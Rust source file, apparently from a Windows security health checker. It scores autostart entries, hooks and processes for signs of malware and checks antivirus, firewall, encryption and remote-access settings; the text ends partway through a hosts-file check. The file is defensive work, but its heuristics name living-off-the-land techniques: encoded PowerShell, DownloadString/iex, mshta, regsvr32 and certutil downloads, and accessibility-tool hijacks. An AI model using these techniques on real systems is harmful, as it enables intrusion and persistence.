//! Whether this PC is protected, and whether something hides in it.
//!
//! This is no antivirus. It points at what looks out of place, and one odd thing alone is never
//! enough for that: plenty of honest programs are not signed, or sit in an unusual folder.

use super::{Check, Judged, READ_FROM, check, day, fine, found, known, times};
use crate::model::facts::Facts;
use crate::model::finding::{Area, Finding, Outcome, Severity, join, join_some};
use crate::model::fix::{Action, Fix, Page, Tool};
use crate::model::format::plural;
use crate::model::happenings::of_windows;
use crate::model::known::remote_control;
use crate::sys::autostart::Source;
use crate::sys::hooks::Kind;
use crate::sys::security::Encryption;
use crate::sys::signature::Signature;
use crate::sys::{DAY, plain_date, system_drive, windows_folder};
use std::net::IpAddr;
use std::path::Path;

const AREA: Area = Area::Security;

pub const CHECKS: &[Check] = &[
    check("antivirus", AREA, "Antivirus", antivirus),
    check("threats", AREA, "What the antivirus found", threats),
    check("exclusions", AREA, "What the antivirus leaves out", exclusions),
    check("autostart", AREA, "Programs that start by themselves", autostart),
    check("hooks", AREA, "Hidden places to start from", hooks),
    check("processes", AREA, "Programs that pretend to be Windows", processes),
    check("firewall", AREA, "Firewall", firewall),
    check("secure-boot", AREA, "Secure Boot", secure_boot),
    check("tpm", AREA, "Security chip", tpm),
    check("encryption", AREA, "Encryption of the drive", encryption),
    check("uac", AREA, "Asking before changes", uac),
    check("memory-integrity", AREA, "Memory integrity", memory_integrity),
    check("smart-screen", AREA, "SmartScreen", smart_screen),
    check("remote-desktop", AREA, "Remote Desktop", remote_desktop),
    check("remote-control", AREA, "Programs for remote control", remote_programs),
    check("file-sharing", AREA, "Old file sharing", file_sharing),
    check("sign-in", AREA, "Signing in without a password", sign_in),
    check("extensions", AREA, "Forced browser extensions", extensions),
    check("proxy", AREA, "Proxy", proxy),
    check("hosts", AREA, "Redirected websites", hosts),
    check("certificates", AREA, "Added certificate authorities", certificates),
];

fn security(page: &str) -> Fix {
    Fix::Open(Page::Security(page.into()))
}

fn antivirus(f: &Facts) -> Judged {
    let all = known(&f.antivirus)?;
    let on: Vec<&str> = all.iter().filter(|a| a.on).map(|a| a.name.as_str()).collect();
    let defender = f.defender.as_ref().ok();
    // It steps back when another one is there.
    let own = defender.filter(|d| d.enabled && !d.mode.contains("Passive"));
    if on.is_empty() && own.is_none() {
        let mut out = Finding::new(
            "antivirus",
            AREA,
            Severity::Critical,
            "No antivirus is switched on",
            "Nothing stops malware on this PC right now.",
        );
        for a in all {
            out = out.evidence(&a.name, "Switched off, or run out");
        }
        if all.is_empty() {
            out = out.evidence("Windows Security", "Knows of none");
        }
        return found(
            out.step(
                "Open Windows Security and switch on virus and threat protection. If another \
                 antivirus is installed but has run out, uninstall it first. Windows' own then \
                 takes over.",
            )
            .fix(security("threat")),
        );
    }
    if let Some(d) = own.filter(|d| !d.real_time) {
        return found(
            Finding::new(
                "real-time",
                AREA,
                Severity::Critical,
                "The antivirus does not look at files when they are opened",
                "Real-time protection is off, so malware is only found by a scan, when it may be \
                 too late.",
            )
            .evidence("Tamper protection", if d.tamper_protection { "On" } else { "Off" })
            .step("Open Windows Security and switch real-time protection on.")
            .step(
                "If it switches itself off again, something on this PC does that. Start an offline \
                 scan there.",
            )
            .fix(security("threat")),
        );
    }
    let old = all.iter().filter(|a| a.on).all(|a| !a.up_to_date) && !on.is_empty();
    let days = own.map_or(0, |d| d.signatures_age);
    if old || days > 7 {
        if own.is_none() {
            return found(
                Finding::new(
                    "signatures",
                    AREA,
                    Severity::Serious,
                    "The antivirus is out of date",
                    "It does not know the malware of the last days.",
                )
                .evidence("Antivirus", join(&on))
                .step(format!("Open {} and check for protection updates.", join(&on)))
                .fix(security("threat")),
            );
        }
        return found(
            Finding::new(
                "signatures",
                AREA,
                Severity::Serious,
                "The antivirus is out of date",
                "It does not know the malware of the last days.",
            )
            .evidence("Antivirus", join(&on))
            .evidence(
                "Signatures",
                match days {
                    0 => "Old".into(),
                    n => format!("From {} ago", plural(n.min(9999) as usize, "day", "days")),
                },
            )
            .step("Update it. If that fails, look at the findings about updates and the network.")
            .fix(Fix::Do(Action::UpdateSignatures))
            .fix(security("threat")),
        );
    }
    let scanned = match own.map(|d| d.quick_scan_age) {
        Some(Some(0)) => ". Looked through this PC today".to_owned(),
        Some(Some(n)) => {
            format!(". Last looked through this PC {} ago", plural(n as usize, "day", "days"))
        }
        Some(None) => ". It has never looked through this PC".into(),
        None => String::new(),
    };
    if let Some(d) = own
        && d.quick_scan_age.is_none_or(|age| age > 30)
    {
        return found(
            Finding::new(
                "scan",
                AREA,
                Severity::Tip,
                "The antivirus has not looked through this PC for a long time",
                "It watches files as they are opened. A scan also finds what has been lying around.",
            )
            .evidence("Last quick scan", match d.quick_scan_age {
                Some(n) => format!("{n} days ago"),
                None => "Never".into(),
            })
            .step("Start a quick scan.")
            .fix(Fix::Do(Action::QuickScan)),
        );
    }
    let name = if on.is_empty() { "Windows' own antivirus".to_owned() } else { join(&on) };
    fine(format!("{name} is on and up to date{scanned}"))
}

fn threats(f: &Facts) -> Judged {
    let all = known(&f.threats)?;
    let active: Vec<_> = all.iter().filter(|t| t.active).collect();
    if !active.is_empty() {
        let mut out = Finding::new(
            "threats",
            AREA,
            Severity::Critical,
            match active[..] {
                [one] => format!("The antivirus found {}, and it is still there", one.name),
                _ => format!("{} threats are still on this PC", active.len()),
            },
            "It was found, but not removed completely.",
        );
        for t in active.iter().take(8) {
            out = out.evidence(&t.name, format!("Found on {}", day(t.at)));
        }
        return found(
            out.step("Open Windows Security and choose what to do with it.")
                .step(
                    "Then start an offline scan there. It restarts the PC and looks before anything \
                     else runs.",
                )
                .step(
                    "Change the passwords of your mail and your bank, from another device. Some \
                     malware steals them.",
                )
                .fix(security("threat"))
                .fix(Fix::Do(Action::FullScan)),
        );
    }
    let recent: Vec<_> = all.iter().filter(|t| t.at > f.now - 30 * DAY).collect();
    if recent.is_empty() {
        return fine(match all.len() {
            0 => "It has found nothing".into(),
            n => format!("Nothing in the last 30 days, {} before that, all removed", times(n)),
        });
    }
    let mut out = Finding::new(
        "threats-removed",
        AREA,
        Severity::Tip,
        format!(
            "The antivirus removed {} in the last 30 days",
            plural(recent.len(), "threat", "threats")
        ),
        "They are gone. It is worth thinking about where they came from.",
    );
    for t in recent.iter().take(8) {
        out = out.evidence(&t.name, format!("Found on {}", day(t.at)));
    }
    found(
        out.step("Start a full scan once, in case something came along with it.")
            .fix(Fix::Do(Action::FullScan))
            .fix(security("threat")),
    )
}

/// Leaves out so much that malware finds a place there.
fn is_wide(exclusion: &str) -> bool {
    let e = exclusion.to_lowercase();
    let e = e.trim_end_matches(['\\', '*']);
    let drive = e.len() == 2 && e.ends_with(':');
    let program =
        [".exe", "exe", ".dll", "dll", ".ps1", "ps1", ".bat", "bat", ".scr", "powershell.exe"];
    drive
        || program.contains(&e)
        || matches!(e, r"c:\users" | r"c:\windows" | r"c:\programdata" | r"c:\program files")
        || e.ends_with(r"\appdata")
        || e.ends_with(r"\appdata\local")
        || e.ends_with(r"\appdata\roaming")
        || e.ends_with(r"\temp")
        || e.ends_with(r"\downloads")
}

fn exclusions(f: &Facts) -> Judged {
    let all = known(&f.exclusions)?;
    let wide: Vec<&String> = all.iter().filter(|e| is_wide(e)).collect();
    if wide.is_empty() {
        return fine(match all.len() {
            0 => "Nothing".to_owned(),
            n => format!("{}: {}", plural(n, "place", "places"), join_some(all, 3)),
        });
    }
    let mut out = Finding::new(
        "exclusions",
        AREA,
        Severity::Serious,
        "The antivirus leaves out places where malware likes to sit",
        "Some programs ask for this to be faster. Malware does it to stay unseen.",
    );
    for e in wide.iter().take(10) {
        out = out.evidence("Left out", e.as_str());
    }
    found(out.step("Remove these exclusions, and start a full scan.").fix(security("threat")))
}

/// Places where programs do not belong, but where malware can write without asking.
pub fn is_odd_place(path: &str) -> bool {
    let p = path.to_lowercase();
    let within = [
        r"\appdata\local\temp\",
        r"\windows\temp\",
        r"\users\public\",
        r"\$recycle.bin\",
        r"\downloads\",
        r"\windows\fonts\",
        r"\perflogs\",
    ];
    // Right in the folder, not in one of its own as proper programs have it.
    let right_in = |folder: &str| {
        p.split_once(folder).is_some_and(|(_, rest)| !rest.contains('\\') && !rest.is_empty())
    };
    within.iter().any(|w| p.contains(w))
        || right_in(r"\appdata\roaming\")
        || right_in(r"\appdata\local\")
        || right_in(r"c:\programdata\")
}

/// Processes that every Windows has, always from its own folder.
const OF_WINDOWS: [&str; 16] = [
    "svchost.exe",
    "lsass.exe",
    "csrss.exe",
    "winlogon.exe",
    "services.exe",
    "smss.exe",
    "wininit.exe",
    "explorer.exe",
    "spoolsv.exe",
    "taskhostw.exe",
    "dwm.exe",
    "conhost.exe",
    "rundll32.exe",
    "dllhost.exe",
    "sihost.exe",
    "fontdrvhost.exe",
];

fn pretends(path: &str) -> bool {
    let name = path.rsplit('\\').next().unwrap_or(path).to_lowercase();
    OF_WINDOWS.contains(&name.as_str()) && Path::new(path).is_absolute() && !of_windows(path)
}

/// `report.pdf.exe`
fn two_endings(path: &str) -> bool {
    let name = path.rsplit('\\').next().unwrap_or(path).to_lowercase();
    let mut parts = name.rsplit('.');
    let last = parts.next().unwrap_or("");
    let before = parts.next().unwrap_or("");
    matches!(last, "exe" | "scr" | "com" | "pif" | "bat" | "cmd")
        && matches!(
            before,
            "pdf" | "doc" | "docx" | "xls" | "xlsx" | "jpg" | "png" | "txt" | "mp4" | "zip"
        )
}

/// Commands that hide what they do, with how much that counts.
fn odd_command(command: &str) -> Option<(u32, &'static str)> {
    let c = command.to_lowercase();
    let web = c.contains("http://") || c.contains("https://");
    let hidden = c.contains("hidden");
    if c.contains("powershell") || c.contains("pwsh") {
        let encoded = c.contains(" -enc") || c.contains(" -ec ") || c.contains("frombase64string");
        let fetches =
            ["downloadstring", "invoke-expression", "iex ", "iex(", "invoke-webrequest", "irm "]
                .iter()
                .any(|w| c.contains(w));
        return match () {
            () if encoded => Some((5, "It runs a script that is written so nobody can read it")),
            () if fetches && web => Some((5, "It runs a script from the internet")),
            () if hidden && is_odd_place(&c) => Some((3, "It runs a script without showing it")),
            () => None,
        };
    }
    let script = c.contains("wscript") || c.contains("cscript");
    match () {
        () if c.contains("mshta") && (web || c.contains("script:")) => {
            Some((5, "It runs a script from a web page"))
        }
        () if c.contains("regsvr32") && web => Some((5, "It loads a library from the internet")),
        () if c.contains("certutil") && c.contains("urlcache") => {
            Some((5, "It uses a tool of Windows to download something"))
        }
        () if (script || c.contains("rundll32")) && is_odd_place(&c) => {
            Some((4, "It runs code from a place where programs do not belong"))
        }
        () => None,
    }
}

/// From here on something is worth showing, and from here on it is alarming.
const ODD: u32 = 4;
const ALARMING: u32 = 5;

/// Everything that is odd about something that starts by itself, and how much it adds up to.
fn oddities(f: &Facts, command: &str, path: &str) -> (u32, Vec<&'static str>) {
    let mut out: Vec<(u32, &'static str)> = Vec::new();
    out.extend(odd_command(command));
    if pretends(path) {
        out.push((5, "It has the name of a part of Windows, but is somewhere else"));
    }
    if two_endings(path) {
        out.push((5, "Its name pretends to be a document"));
    }
    if let Some(file) = f.files.get(path) {
        match file.signature {
            Signature::Unsigned => out.push((2, "Nobody has signed it")),
            Signature::Untrusted(_) => out.push((3, "Its signature is not valid")),
            _ => {}
        }
    }
    if is_odd_place(path) {
        out.push((2, "It is in a place where programs do not belong"));
    }
    (out.iter().map(|(points, _)| points).sum(), out.into_iter().map(|(_, why)| why).collect())
}

fn autostart(f: &Facts) -> Judged {
    let entries = known(&f.autostart)?;
    let services = known(&f.services)?;
    let mut odd: Vec<(u32, Finding)> = Vec::new();
    let mut unsigned: Vec<&str> = Vec::new();
    for e in entries.iter().filter(|e| e.enabled && !e.missing) {
        let path = e.exe.as_ref().map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();
        let (points, why) = oddities(f, &e.command, &path);
        if points < ODD {
            // Store apps are signed as a whole, not file by file.
            if e.at_start
                && e.source != Source::Store
                && f.files.get(&path).is_some_and(|x| x.signature == Signature::Unsigned)
            {
                unsigned.push(&e.name);
            }
            continue;
        }
        let off = Action::Startup {
            source: e.source,
            id: e.id.clone(),
            name: e.name.clone(),
            enabled: false,
        };
        let place = format!("{}: {}", e.source.label(), e.id);
        odd.push((
            points,
            suspicious(f, &e.name, &e.command, &path, &place, &why, points).fix(Fix::Do(off)),
        ));
    }
    for s in services.iter().filter(|s| !s.kernel) {
        let Some(path) = s.file() else { continue };
        let (points, why) = oddities(f, &s.command, &path);
        if points >= ODD {
            let place = format!("Service {}", s.name);
            let finding = suspicious(f, &s.display, &s.command, &path, &place, &why, points);
            odd.push((points, finding.fix(Fix::Open(Page::Tool(Tool::Services)))));
        }
    }
    if odd.is_empty() {
        let count = entries.iter().filter(|e| e.enabled && e.at_start).count();
        let note = match unsigned.is_empty() {
            true => String::new(),
            false => format!(
                ". Not signed, which is common for small tools: {}",
                join_some(&unsigned, 4)
            ),
        };
        return fine(format!(
            "None of {} looks out of place{note}",
            plural(count + services.iter().filter(|s| !s.kernel).count(), "entry", "entries")
        ));
    }
    odd.sort_by_key(|(points, _)| std::cmp::Reverse(*points));
    Ok(Outcome::Found(odd.into_iter().take(8).map(|(_, finding)| finding).collect()))
}

fn suspicious(
    f: &Facts,
    name: &str,
    command: &str,
    path: &str,
    place: &str,
    why: &[&str],
    points: u32,
) -> Finding {
    let severity = if points >= ALARMING { Severity::Serious } else { Severity::Warning };
    let mut out = Finding::new(
        format!("odd:{}", place.to_lowercase()),
        AREA,
        severity,
        format!("{name} starts by itself and looks out of place"),
        "This does not prove that it is malware. If you know it and want it, ignore this.",
    )
    .evidence("Command", command.chars().take(300).collect::<String>())
    .evidence("Starts from", place);
    out.clues = why.iter().map(|w| format!("{w}.")).collect();
    if let Some(file) = f.files.get(path) {
        out = out.evidence("Signed by", file.signature.label());
        if file.created > 0 {
            out = out.evidence("Here since", day(file.created));
        }
        out = out.fix(Fix::show(path));
    }
    out.step("If you do not know it, switch it off here and start a full scan of the antivirus.")
        .step("Search the web for its name together with the folder it is in.")
        .fix(Fix::Do(Action::FullScan))
}

/// Tools for people with a disability, which can be opened before anybody has signed in.
const BEFORE_SIGN_IN: [&str; 7] = [
    "sethc.exe",
    "utilman.exe",
    "osk.exe",
    "magnify.exe",
    "narrator.exe",
    "displayswitch.exe",
    "atbroker.exe",
];

fn hooks(f: &Facts) -> Judged {
    let wmi = known(&f.wmi_hooks)?;
    let mut findings = Vec::new();
    let mut notes = Vec::new();
    for h in f.hooks.iter().chain(wmi) {
        let target = h.target.to_lowercase();
        // The usual way to replace Task Manager, which vocs-taskmgr and Process Explorer offer.
        if h.kind == Kind::Debugger && target == "taskmgr.exe" {
            notes.push("Another program opens instead of Task Manager");
            continue;
        }
        let (severity, title, detail) = match h.kind {
            Kind::Debugger if BEFORE_SIGN_IN.contains(&target.as_str()) => (
                Severity::Critical,
                format!("Something else opens instead of {}", h.target),
                "This tool can be opened before anybody has signed in. Putting another program in \
                 its place is a known way to get into a PC without a password.",
            ),
            Kind::Debugger => (
                Severity::Warning,
                format!("Something else opens instead of {}", h.target),
                "Tools for developers do that, and malware does it to block antivirus programs.",
            ),
            Kind::Watcher => (
                Severity::Serious,
                format!("A program starts whenever {} ends", h.target),
                "Hardly any honest program uses this.",
            ),
            Kind::Shell => (
                Severity::Serious,
                "Something else starts together with the desktop".into(),
                "Windows has only its own programs in this place.",
            ),
            Kind::Library => (
                Severity::Serious,
                "A library is loaded into every program".into(),
                "It can see and change what they do. Some old security programs work this way, and \
                 so does malware.",
            ),
            Kind::SignIn => (
                Severity::Serious,
                "A library gets to see passwords when somebody signs in".into(),
                "Windows has only its own in this place. Programs for smart cards or companies may \
                 add one.",
            ),
            Kind::Boot => (
                Severity::Warning,
                "A program runs before Windows starts".into(),
                "Programs for partitions and drives do that for one start. If it stays, look at it.",
            ),
            Kind::Wmi => (
                Severity::Serious,
                "A program is started by a hidden event of Windows".into(),
                "Malware likes this place, as hardly any tool shows it. Some programs of PC makers \
                 use it too.",
            ),
            Kind::Script => (
                Severity::Warning,
                "A script runs whenever you sign in".into(),
                "Companies use this. On your own PC it is unusual.",
            ),
        };
        if f.machine.managed && matches!(h.kind, Kind::Script | Kind::SignIn) {
            notes.push("Your company or school has set something up");
            continue;
        }
        findings.push(
            Finding::new(format!("hook:{}", h.place.to_lowercase()), AREA, severity, title, detail)
                .evidence("What runs", &h.value)
                .evidence("Place", &h.place)
                .step("Search the web for what runs there. If it belongs to a program you know, ignore this.")
                .step("If not, start a full scan, and an offline scan in Windows Security.")
                .fix(Fix::Do(Action::FullScan))
                .fix(security("threat")),
        );
    }
    if !findings.is_empty() {
        return Ok(Outcome::Found(findings));
    }
    notes.dedup();
    fine(match notes.is_empty() {
        true => "Nothing there that does not belong to Windows".to_owned(),
        false => notes.join(". "),
    })
}

fn processes(f: &Facts) -> Judged {
    let load = known(&f.load)?;
    let fakes: Vec<_> = load
        .processes
        .iter()
        .filter_map(|p| Some((p, p.path.as_deref()?)))
        .filter(|(_, path)| pretends(path))
        .collect();
    if fakes.is_empty() {
        return fine(format!(
            "None of {} does",
            plural(load.processes.len(), "process", "processes")
        ));
    }
    let mut out = Finding::new(
        "processes",
        AREA,
        Severity::Critical,
        match fakes[..] {
            [(p, _)] => format!("A program pretends to be {}, a part of Windows", p.name),
            _ => format!("{} programs pretend to be parts of Windows", fakes.len()),
        },
        format!(
            "The real one is always in {}. Honest programs have no reason to take such a name.",
            windows_folder()
        ),
    );
    for (p, path) in fakes.iter().take(8) {
        out = out.evidence_with(format!("{} ({})", p.name, p.pid), *path, Fix::show(*path));
    }
    found(
        out.step("Disconnect the PC from the internet.")
            .step("Start an offline scan in Windows Security.")
            .fix(security("threat"))
            .fix(Fix::Do(Action::FullScan)),
    )
}

fn firewall(f: &Facts) -> Judged {
    let own = known(&f.firewall)?;
    if let Some(other) = f.other_firewalls.iter().flatten().find(|o| o.on) {
        return fine(format!("{} is on", other.name));
    }
    let off: Vec<&str> =
        [(own.domain, "company"), (own.private, "private"), (own.public, "public")]
            .into_iter()
            .filter(|(on, _)| !on)
            .map(|(_, name)| name)
            .collect();
    if off.is_empty() {
        return fine("On for all networks");
    }
    let severity = if own.off_here { Severity::Serious } else { Severity::Warning };
    found(
        Finding::new(
            "firewall",
            AREA,
            severity,
            if own.off_here {
                "The firewall is off in the network you are in".to_owned()
            } else {
                format!("The firewall is off for {} networks", join(&off))
            },
            "Other devices in the same network can reach every program on this PC that listens.",
        )
        .evidence("Off for", format!("{} networks", join(&off)))
        .step("Open Windows Security and switch it on for the networks listed above. If a program stops working afterwards, allow just that one.")
        .fix(security("network")),
    )
}

fn secure_boot(f: &Facts) -> Judged {
    match f.secure_boot.on {
        None => return fine("This PC starts the old way, which does not have it"),
        Some(false) => {
            return found(
                Finding::new(
                    "secure-boot",
                    AREA,
                    Severity::Tip,
                    "Secure Boot is off",
                    "Malware could start before Windows, where no antivirus sees it. Some games \
                     also ask for it.",
                )
                .evidence(READ_FROM, "System Information (msinfo32), at Secure Boot State")
                .step(format!("Switch it on in the BIOS of the {}.", f.board()))
                .step("Have the BitLocker key at hand if the drive is encrypted. It may be asked for once.")
                .fix(Fix::search(format!("{} enable secure boot", f.board()))),
            );
        }
        Some(true) => {}
    }
    // Microsoft lists the expiry dates and this value under <https://support.microsoft.com/help/5062710>.
    match f.secure_boot.certificates.as_deref() {
        Some("Updated") => fine("On, with the new certificates"),
        None => fine("On"),
        Some(state) => found(
            Finding::new(
                "boot-certificates",
                AREA,
                Severity::Warning,
                "Secure Boot still uses certificates that expired in 2026",
                "Windows starts as before, but its start no longer gets new protection against \
                 malware.",
            )
            .evidence("State of the new ones", state)
            .step("Install all updates of Windows, and restart it once or twice.")
            .step(format!("If that does not help, install the newest BIOS for the {}.", f.board()))
            .fix(Fix::settings("windowsupdate"))
            .fix(Fix::Open(Page::Web("https://support.microsoft.com/help/5062710".into()))),
        ),
    }
}

fn tpm(f: &Facts) -> Judged {
    match f.tpm {
        Some(2) => fine("Version 2.0"),
        _ if f.machine.virtual_machine => fine("Not needed in a virtual machine"),
        old => found(
            Finding::new(
                "tpm",
                AREA,
                Severity::Tip,
                match old {
                    None => "The security chip is missing or switched off",
                    Some(_) => "The security chip is an old version",
                },
                "It keeps keys safe, for encryption and for signing in with a PIN or your face. \
                 Windows 11 needs version 2.0.",
            )
            .evidence("Version", old.map_or("None found".into(), |n| format!("{n}.x")))
            .step(
                "Most PCs since 2016 have it, but switched off. Look in the BIOS for TPM, PTT \
                 (Intel) or fTPM (AMD).",
            )
            .fix(Fix::search(format!("{} enable TPM", f.board()))),
        ),
    }
}

fn encryption(f: &Facts) -> Judged {
    let state = known(&f.encryption)?;
    let (severity, title, detail) = match state {
        Encryption::On => return fine("On for the drive with Windows"),
        Encryption::InProgress => return fine("Being switched on or off right now"),
        Encryption::Suspended => (
            Severity::Warning,
            "The encryption of the drive is suspended",
            "The key lies next to the lock, so it protects nothing. Updates of the BIOS do that for \
             one start.",
        ),
        Encryption::Off if f.machine.laptop => (
            Severity::Warning,
            "The drive of this laptop is not encrypted",
            "Whoever finds or steals it can read everything on it, also without your password.",
        ),
        Encryption::Off => (
            Severity::Tip,
            "The drive is not encrypted",
            "Whoever gets hold of it can read everything on it, also without your password.",
        ),
    };
    found(
        Finding::new("encryption", AREA, severity, title, detail)
            .evidence("Drive", system_drive())
            .evidence("BitLocker", if *state == Encryption::Off { "Off" } else { "Suspended" })
            .step(
                "Switch it on, and keep the recovery key somewhere else than on this PC. Without \
                 it, nobody can help you if Windows ever asks for it.",
            )
            .fix(Fix::settings("deviceencryption")),
    )
}

fn uac(f: &Facts) -> Judged {
    let (severity, title) = match (f.doors.uac, f.doors.silent_admin) {
        (true, false) => return fine("Windows asks before a program changes the PC"),
        (false, _) => (Severity::Serious, "Every program has all rights on this PC"),
        (true, true) => (Severity::Warning, "Programs get administrator rights without asking"),
    };
    found(
        Finding::new(
            "uac",
            AREA,
            severity,
            title,
            "Windows normally asks before a program changes something for everybody. That is \
             switched off, so malware gets full control without you noticing.",
        )
        .evidence(
            READ_FROM,
            format!(
                r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System, {}: 0",
                if f.doors.uac { "ConsentPromptBehaviorAdmin" } else { "EnableLUA" }
            ),
        )
        .step("Open Start, enter \"UAC\", and move the slider to the second position from the top.")
        .fix(Fix::search("windows 11 turn on user account control")),
    )
}

fn memory_integrity(f: &Facts) -> Judged {
    let on = *known(&f.memory_integrity)?;
    if on && f.doors.blocks_bad_drivers != Some(false) {
        return fine("On, and drivers known to be dangerous are blocked");
    }
    found(
        Finding::new(
            "memory-integrity",
            AREA,
            Severity::Tip,
            if on { "Dangerous drivers are not blocked" } else { "Memory integrity is off" },
            "It keeps faulty and malicious drivers from changing the heart of Windows. It can cost \
             a few percent of speed in games, so some people leave it off on purpose.",
        )
        .evidence("Memory integrity", if on { "On" } else { "Off" })
        .evidence(
            "Blocking dangerous drivers",
            match f.doors.blocks_bad_drivers {
                Some(false) => "Off",
                _ => "On",
            },
        )
        .step("Switch it on under Core isolation. Windows says if a driver stands in the way.")
        .fix(security("devicesecurity")),
    )
}

fn smart_screen(f: &Facts) -> Judged {
    if f.doors.smart_screen {
        return fine("Warns about unknown programs from the internet");
    }
    found(
        Finding::new(
            "smart-screen",
            AREA,
            Severity::Warning,
            "Windows no longer warns about unknown programs",
            "SmartScreen is off. It stops many fake programs before they run for the first time.",
        )
        .evidence(READ_FROM, r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer")
        .step("Switch on \"Check apps and files\".")
        .fix(security("appbrowser")),
    )
}

fn remote_desktop(f: &Facts) -> Judged {
    if !f.doors.remote_desktop {
        return fine("Off");
    }
    if f.doors.remote_desktop_secure {
        if f.machine.managed {
            return fine("On, as set up by your company or school");
        }
        return found(
            Finding::new(
                "remote-desktop",
                AREA,
                Severity::Tip,
                "This PC can be used over the network",
                "Remote Desktop is on. Whoever knows a user name and password of this PC can sign \
                 in from another one.",
            )
            .evidence("Remote Desktop", "On, for those who can sign in")
            .step("If you do not use it, switch it off.")
            .step("If you do, use a long password, and never open port 3389 in your router.")
            .fix(Fix::settings("remotedesktop")),
        );
    }
    found(
        Finding::new(
            "remote-desktop",
            AREA,
            Severity::Serious,
            "Remote Desktop is open to anybody who tries",
            "It shows the sign-in page before it asks who is there. Attackers have used that to get \
             in without a password.",
        )
        .evidence("Remote Desktop", "On")
        .evidence("Network Level Authentication", "Off")
        .step("Switch it off, or switch on \"Require devices to use Network Level Authentication\".")
        .fix(Fix::settings("remotedesktop"))
        .fix(Fix::Open(Page::Tool(Tool::RemoteSettings))),
    )
}

fn remote_programs(f: &Facts) -> Judged {
    let services = f.services.iter().flatten().map(|s| s.display.as_str());
    let programs = f.programs.iter().map(|p| p.name.as_str());
    let mut names: Vec<&str> = programs.chain(services).filter_map(remote_control).collect();
    names.sort_unstable();
    names.dedup();
    if names.is_empty() {
        return fine("None of the common ones is installed");
    }
    let severity = if names.len() > 1 { Severity::Warning } else { Severity::Tip };
    let mut out = Finding::new(
        "remote-control",
        AREA,
        severity,
        format!("{} can let somebody else use this PC", join(&names)),
        "That is fine if you installed it for yourself or your helpdesk. If somebody on the phone \
         asked you to, it was a swindler.",
    );
    for p in f.programs.iter().filter(|p| remote_control(&p.name).is_some()).take(5) {
        out = out.evidence(
            &p.name,
            match p.installed {
                0 => "Installed".into(),
                at => format!("Installed on {}", plain_date(at)),
            },
        );
    }
    for s in f.services.iter().flatten().filter(|s| remote_control(&s.display).is_some()).take(5) {
        out = out.evidence(&s.display, if s.running { "Runs right now" } else { "Does not run" });
    }
    found(
        out.step("If you do not need it, uninstall it.")
        .step(
            "If somebody on the phone made you install it: disconnect the PC from the internet, \
             uninstall it, and call your bank on the number of your card. Change your passwords \
             from another device.",
        )
        .fix(Fix::settings("appsfeatures")),
    )
}

fn file_sharing(f: &Facts) -> Judged {
    if !f.doors.old_file_sharing {
        return fine("Off");
    }
    found(
        Finding::new(
            "file-sharing",
            AREA,
            Severity::Serious,
            "The old way of sharing files is switched on",
            "SMB 1 is from the 1980s. The WannaCry worm used a hole in it to spread. Only very old \
             network drives and printers still need it.",
        )
        .evidence("SMB 1", "Installed")
        .step("Open Windows features and remove the tick at \"SMB 1.0/CIFS File Sharing Support\".")
        .fix(Fix::Open(Page::Tool(Tool::WindowsFeatures))),
    )
}

fn sign_in(f: &Facts) -> Judged {
    if !f.doors.password_in_registry {
        return fine("No password lies around");
    }
    found(
        Finding::new(
            "sign-in",
            AREA,
            Severity::Warning,
            "Your password can be read by every program",
            "Windows signs in by itself. For that, your password is stored in the registry as \
             plain text.",
        )
        .evidence(READ_FROM, r"HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon")
        .step(
            "Use Autologon from Microsoft's Sysinternals instead, which encrypts it, or sign in \
             with a PIN.",
        )
        .fix(Fix::search("sysinternals autologon")),
    )
}

fn extensions(f: &Facts) -> Judged {
    let all = &f.doors.forced_extensions;
    if all.is_empty() {
        return fine("None");
    }
    if f.machine.managed {
        return fine(format!("{}, set by your company or school", all.len()));
    }
    let mut out = Finding::new(
        "extensions",
        AREA,
        Severity::Warning,
        format!(
            "{} into your browser by force",
            match all.len() {
                1 => "An extension was put".to_owned(),
                n => format!("{n} extensions were put"),
            }
        ),
        "They cannot be removed in the browser. Companies do that on their PCs. On your own it is \
         a sign of adware.",
    );
    for (browser, id) in all.iter().take(10) {
        let page = match browser.as_str() {
            "Edge" => format!("https://microsoftedge.microsoft.com/addons/detail/{id}"),
            _ => format!("https://chromewebstore.google.com/detail/{id}"),
        };
        out = out.evidence_with(browser, id, Fix::Open(Page::Web(page)));
    }
    found(
        out.step("Look up what they are. Some come with programs you installed.")
            .step("If you do not want them, uninstall the program that brought them, then start a full scan.")
            .fix(Fix::Do(Action::FullScan)),
    )
}

fn proxy(f: &Facts) -> Judged {
    let p = &known(&f.net)?.proxy;
    if !p.on && p.script.is_empty() {
        return fine("None, programs connect directly");
    }
    let server = if p.on { &p.server } else { &p.script };
    if f.machine.managed {
        return fine(format!("{server}, set by your company or school"));
    }
    // `127.0.0.1:8080`, or `http=127.0.0.1:8080;https=…`
    let address = server.split(';').next().unwrap_or("").rsplit('=').next().unwrap_or("");
    let port = address.rsplit(':').next().and_then(|port| port.parse::<u16>().ok());
    let here = address.starts_with("127.") || address.starts_with("localhost");
    let answers =
        port.is_some_and(|port| f.conns.iter().any(|c| c.listening() && c.local.port() == port));
    let (severity, title, detail) = if p.on && here && !answers {
        (
            Severity::Serious,
            "Websites cannot open, as the proxy is gone",
            "Windows sends everything through a program on this PC that no longer runs. Some VPN \
             programs and adware leave that behind.",
        )
    } else {
        (
            Severity::Tip,
            "Your web traffic takes a detour",
            "It goes through a proxy, which sees which websites you visit. VPN programs and tools \
             for developers set that up, and so does adware.",
        )
    };
    let mut out = Finding::new("proxy", AREA, severity, title, detail)
        .evidence("Goes through", server)
        .step("If you did not set this up and do not use a VPN, switch it off.");
    if p.on {
        out = out.fix(Fix::Do(Action::Proxy(false)));
    }
    found(out.fix(Fix::settings("network-proxy")))
}

fn hosts(f: &Facts) -> Judged {
    let lines = &known(&f.net)?.hosts;
    // Nobody but malware wants to keep a PC from its updates or its antivirus.
    const GUARDS: [&str; 14] = [
        "windowsupdate",
        "update.microsoft.com",
        "defender",
        "kaspersky",
        "bitdefender",
        "malwarebytes",
        "avast",
        "avg.com",
        "eset.com",
        "sophos",
        "mcafee",
        "norton",
        "trendmicro",
        "virustotal",
    ];
    let blocked: Vec<&(String, String)> =
        lines.iter().filter(|(_, name)| GUARDS.iter().any(|g| name.contains(g))).collect();
    if !blocked.is_empty() {
        let mut out = Finding::new(
            "hosts",
            AREA,
            Severity::Serious,
